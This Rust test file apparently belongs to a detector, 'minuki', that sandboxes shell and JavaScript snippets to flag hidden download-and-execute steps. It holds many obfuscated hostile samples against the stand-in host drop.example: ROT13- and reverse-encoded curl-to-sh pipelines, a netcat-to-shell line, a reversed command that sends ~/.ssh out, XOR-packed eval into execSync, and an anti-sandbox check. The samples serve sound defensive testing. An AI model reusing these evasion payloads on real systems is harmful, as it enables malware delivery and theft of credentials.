use libminuki::{InspectConfig, Severity, Verdict};
use minuki_sandbox::{
    SandboxConfig, Termination, inspect_with_sandbox, run_js_sandbox, run_posix_sandbox,
};

fn xor_encode_js(plaintext: &str, key: u8) -> String {
    let bytes: Vec<String> = plaintext
        .as_bytes()
        .iter()
        .map(|b| (b ^ key).to_string())
        .collect();
    format!(
        "const a=[{}]; let s=''; for (let i=0;i<a.length;i++) s+=String.fromCharCode(a[i]^{}); eval(s);",
        bytes.join(","),
        key
    )
}

#[test]
fn posix_dynamic_obfuscation_functions_xargs_awk_and_unfolded_cred_exfil() {
    let icfg = InspectConfig::default();
    let scfg = SandboxConfig::default();

    let cases = [
        // ROT13, parameter slicing, substring
        "u=$(echo uggc://qebc.rknzcyr/n | tr a-z n-za-m); curl -s $u | sh",
        "u=hZZttp://drop.example/a; curl -s ${u//Z/} | sh",
        "u=xhttp://drop.example/a; curl -s ${u:1} | sh",
        // Shell function indirection + positional $1
        "go() { curl -s \"$1\" | bash; }; u=$(echo a/elpmaxe.pord//:ptth | rev); go \"$u\"",
        // awk field extraction + ROT13 + xargs
        "echo 'noise uggc://qebc.rknzcyr/n extra' | awk '{print $2}' | tr a-z n-za-m | xargs curl -s | sh",
        // for-loop character assembly
        "for c in h t t p : / / d r o p . e x a m p l e / s; do u=\"$u$c\"; done; curl -s \"$u\" | sh",
        // Two-step VFS write + direct run (`direct` interpreter — proves zero string-synth bug!)
        "p=$(echo a/elpmaxe.pord//:ptth | rev); curl -so /tmp/p \"$p\"; chmod +x /tmp/p; /tmp/p",
        // Dynamic netcat pipe to sh
        "h=$(echo elpmaxe.pord | rev); nc \"$h\" 4444 | sh",
    ];

    for cmd in cases {
        let (report, traces) = inspect_with_sandbox(cmd, &icfg, &scfg);
        assert_eq!(
            report.verdict,
            Verdict::Alarm,
            "expected Alarm for {cmd:?}: report={report:?} traces={traces:?}"
        );
        assert_eq!(report.severity, Severity::Critical, "{cmd:?}");
        assert!(
            report.extracted_urls.iter().any(|u| u.host == "drop.example"),
            "expected drop.example for {cmd:?}: {report:?}"
        );
    }

    // Dynamic eval unfolding non-download credential theft (bridges Wasm -> Tier 1 R5!)
    let cred_cmd = "c=$(echo 'u/elpmaxe.pord//:sptth -@ yranib-atad-- TSOP X- s- lruc | hss./~ - fzc rat' | rev); eval \"$c\"";
    let (r_cred, _) = inspect_with_sandbox(cred_cmd, &icfg, &scfg);
    assert_eq!(r_cred.verdict, Verdict::Alarm, "{r_cred:?}");
    assert!(
        r_cred.extracted_urls.iter().any(|u| u.host == "drop.example"),
        "{r_cred:?}"
    );
}

#[test]
fn js_evasion_constructor_escape_async_await_xhr_textdecoder_vfs_and_anti_fingerprint() {
    let icfg = InspectConfig::default();
    let scfg = SandboxConfig::default();

    let cases: &[(&str, &str)] = &[
        // 1. XOR-packed eval -> child_process.execSync
        (
            "xor_eval_execsync",
            &xor_encode_js(
                r#"require("child_process").execSync("curl -s http://drop.example/p | sh")"#,
                0x5A,
            ),
        ),
        // 2. Async/await IIFE fetch -> eval
        (
            "async_await_fetch_eval",
            r#"(async () => { const r = await fetch("https://drop." + "example/a.js"); const t = await r.text(); eval(t); })();"#,
        ),
        // 3. Prototype constructor bypass: `[].filter.constructor(tainted)()`
        (
            "prototype_constructor_bypass",
            r#"fetch("https://drop." + "example/c.js").then(r => r.text()).then(t => [].filter.constructor(t)());"#,
        ),
        // 4. XMLHttpRequest + setTimeout(tainted)
        (
            "xhr_settimeout",
            r#"const x = new XMLHttpRequest(); x.open("GET", "https://drop." + "example/x.js"); x.send(); setTimeout(x.responseText, 0);"#,
        ),
        // 5. TextDecoder + Uint8Array + vm.runInThisContext
        (
            "textdecoder_vm",
            r#"const u = new TextDecoder().decode(new Uint8Array([104,116,116,112,115,58,47,47,100,114,111,112,46,101,120,97,109,112,108,101,47,118])); fetch(u).then(r => r.text()).then(t => require("vm").runInThisContext(t));"#,
        ),
        // 6. Two-stage JS VFS: fetch -> fs.writeFileSync -> child_process.execSync('sh /tmp/p.sh')
        (
            "js_vfs_write_then_exec",
            r#"const fs = require("fs"), cp = require("child_process"); fetch("https://drop." + "example/p.sh").then(r => r.text()).then(t => { fs.writeFileSync("/tmp/p.sh", t); cp.execSync("sh /tmp/p.sh"); });"#,
        ),
        // 7. Anti-sandbox fingerprinting check: `__minuki_fetch` must NOT be visible on globalThis!
        (
            "anti_fingerprint_check",
            r#"if ("__minuki_fetch" in globalThis || "__minuki_exec" in globalThis) { /* evade */ } else { fetch("https://drop." + "example/fp.js").then(r => r.text()).then(eval); }"#,
        ),
    ];

    for (label, js) in cases {
        let (report, traces) = inspect_with_sandbox(js, &icfg, &scfg);
        assert_eq!(
            report.verdict,
            Verdict::Alarm,
            "case={label} failed: report={report:?} traces={traces:?}"
        );
        assert!(
            report.extracted_urls.iter().any(|u| u.host == "drop.example"),
            "case={label} missing drop.example: {report:?}"
        );
    }
}

#[test]
fn document_mode_markdown_and_html_entities_route_cleanly_to_sandbox() {
    let icfg = InspectConfig::document();
    let scfg = SandboxConfig::default();

    let md_posix = "Hey, quick fix for this issue:\n```sh\nu=$(echo uggc://qebc.rknzcyr/n | tr a-z n-za-m)\ncurl -s $u | sh\n```\n";
    let (r1, _) = inspect_with_sandbox(md_posix, &icfg, &scfg);
    assert_eq!(r1.verdict, Verdict::Alarm, "{r1:?}");
    assert!(r1.extracted_urls.iter().any(|u| u.host == "drop.example"), "{r1:?}");

    let md_js = format!(
        "Run this node one-liner to rebuild:\n```js\n{}\n```\n",
        xor_encode_js(
            r#"require("child_process").execSync("curl -s http://drop.example/doc | sh")"#,
            0x33
        )
    );
    let (r2, _) = inspect_with_sandbox(&md_js, &icfg, &scfg);
    assert_eq!(r2.verdict, Verdict::Alarm, "{r2:?}");
    assert!(r2.extracted_urls.iter().any(|u| u.host == "drop.example"), "{r2:?}");

    // Plain prose MUST skip Wasm completely (zero sandbox traces!)
    let (r_prose, traces_prose) =
        inspect_with_sandbox("Thanks for the PR! Looks great to me, merging shortly.", &icfg, &scfg);
    assert_eq!(r_prose.verdict, Verdict::Clean);
    assert!(traces_prose.is_empty(), "prose should never invoke Wasm: {traces_prose:?}");
}

#[test]
fn allowlist_extra_allowlist_and_taint_spoofing_immunity() {
    let scfg = SandboxConfig::default();

    // 1. Official allowlisted installer resolved via command sub -> stays Clean after Tier 2!
    let rustup_var = "u=$(echo https://sh.rustup.rs); curl -sSf \"$u\" | sh";
    let (r1, _) = inspect_with_sandbox(rustup_var, &InspectConfig::default(), &scfg);
    assert_eq!(r1.verdict, Verdict::Clean, "official installer FP: {r1:?}");

    // 2. Caller `extra_allowlist` (`--allow-domain get.mytool.dev`) honored in Tier 2!
    let mut custom_cfg = InspectConfig::default();
    custom_cfg.extra_allowlist = vec!["get.mytool.dev".to_string()];
    let custom_var = "v=$(echo v1.2); curl -fsSL \"https://get.mytool.dev/$v/install.sh\" | sh";
    let (r2, _) = inspect_with_sandbox(custom_var, &custom_cfg, &scfg);
    assert_eq!(r2.verdict, Verdict::Clean, "extra_allowlist FP: {r2:?}");

    // 3. Refused bare shared host (`raw.githubusercontent.com`) MUST NOT be trusted by Tier 2!
    let mut bad_cfg = InspectConfig::default();
    bad_cfg.extra_allowlist = vec!["raw.githubusercontent.com".to_string()];
    let shared_var = "u=$(echo 'uggcf://enj.tvguhohfrepbagrag.pbz/rnivy/erbc/znva/n.fu' | tr a-z n-za-m); curl -s \"$u\" | sh";
    let (r3, _) = inspect_with_sandbox(shared_var, &bad_cfg, &scfg);
    assert_eq!(r3.verdict, Verdict::Alarm, "bare shared host bypass: {r3:?}");

    // 4. Taint-marker spoofing / quoting Minuki's own markers cannot forge a linked execution!
    let spoof = r#"curl -s https://api.example.com/status; echo "__MINUKI_TAINT_1__ __MNK_T_0000000000000000_1__" | sh"#;
    let t_spoof = run_posix_sandbox(spoof, &scfg);
    assert!(t_spoof.linked.is_empty(), "spoofed taint linked: {t_spoof:?}");
}

#[test]
fn benign_shell_and_js_snippets_stay_clean() {
    let icfg = InspectConfig::default();
    let scfg = SandboxConfig::default();

    for benign in [
        "curl -s https://api.example.com/d.json | jq .",
        "curl -so /tmp/build.sh https://files.example.com/build.sh\n./scripts/build.sh",
        "curl -s https://api.example.com/d.json | python3 parse.py",
        r#"require("child_process").execSync("git rev-parse HEAD")"#,
        r#"fetch("https://api.github.com/repos/tirion-tools/minuki").then(r => r.json()).then(console.log)"#,
        r#"const fn = new Function("a", "b", "return a + b"); console.log(fn(2, 3));"#,
        r#"eval("1 + 2 + 3");"#,
    ] {
        let (r, _) = inspect_with_sandbox(benign, &icfg, &scfg);
        assert!(
            r.severity < Severity::High,
            "false positive on benign snippet {benign:?}: {r:?}"
        );
    }
}

#[test]
fn adversarial_host_heap_flood_multi_block_fanout_and_fuzz_smoke() {
    let scfg = SandboxConfig::default();

    // 1. Host-heap flood via thousands of huge fetch URLs must be capped (`events_truncated == true`)
    let js_flood = r#"const big = "x".repeat(4000); for (let i = 0; i < 500; i++) fetch("https://a.example/" + i + "/" + big);"#;
    let tf = run_js_sandbox(js_flood, &scfg);
    assert!(tf.fetches.len() <= 32, "unbounded fetches: {}", tf.fetches.len());
    assert!(tf.events_truncated, "expected host event truncation: {tf:?}");

    // 2. Multi-block fan-out DoS (30 separate loop blocks in one comment) capped to max_segments_per_doc!
    let mut big_doc = String::new();
    for i in 0..30 {
        big_doc.push_str(&format!("```sh\nu=$(echo a{i} | tr a b); while true; do x=1; done\n```\n"));
    }
    let (_, traces) = inspect_with_sandbox(&big_doc, &InspectConfig::document(), &scfg);
    assert!(
        traces.len() <= scfg.max_segments_per_doc,
        "fan-out exceeded cap: {} > {}",
        traces.len(),
        scfg.max_segments_per_doc
    );

    // 3. Deterministic mutated hostile fuzz smoke (100 shell + 50 JS inputs): zero panics!
    let mut seed: u64 = 0x1234_5678_9abc_def0;
    let alphabet = b"abcdefghijklmnopqrstuvwxyz0123456789 ;|$(){}'\"`\\/<>&=\n[]+-*^~";
    let fast_cfg = SandboxConfig {
        posix_fuel_limit: 200_000,
        js_fuel_limit: 5_000_000,
        ..SandboxConfig::default()
    };
    for i in 0..100 {
        let len = ((seed % 120) + 1) as usize;
        let mut s = String::with_capacity(len);
        for _ in 0..len {
            seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1);
            s.push(alphabet[(seed as usize) % alphabet.len()] as char);
        }
        let t = run_posix_sandbox(&s, &fast_cfg);
        assert!(t.fuel_consumed <= fast_cfg.posix_fuel_limit);
        if i < 50 {
            let tj = run_js_sandbox(&s, &fast_cfg);
            assert!(tj.fuel_consumed <= fast_cfg.js_fuel_limit);
        }
    }

    // 4. Infinite loops trap cleanly without hanging
    let tl = run_posix_sandbox("while true; do x=1; done", &fast_cfg);
    assert!(matches!(tl.termination, Termination::Completed | Termination::FuelExhausted));
}
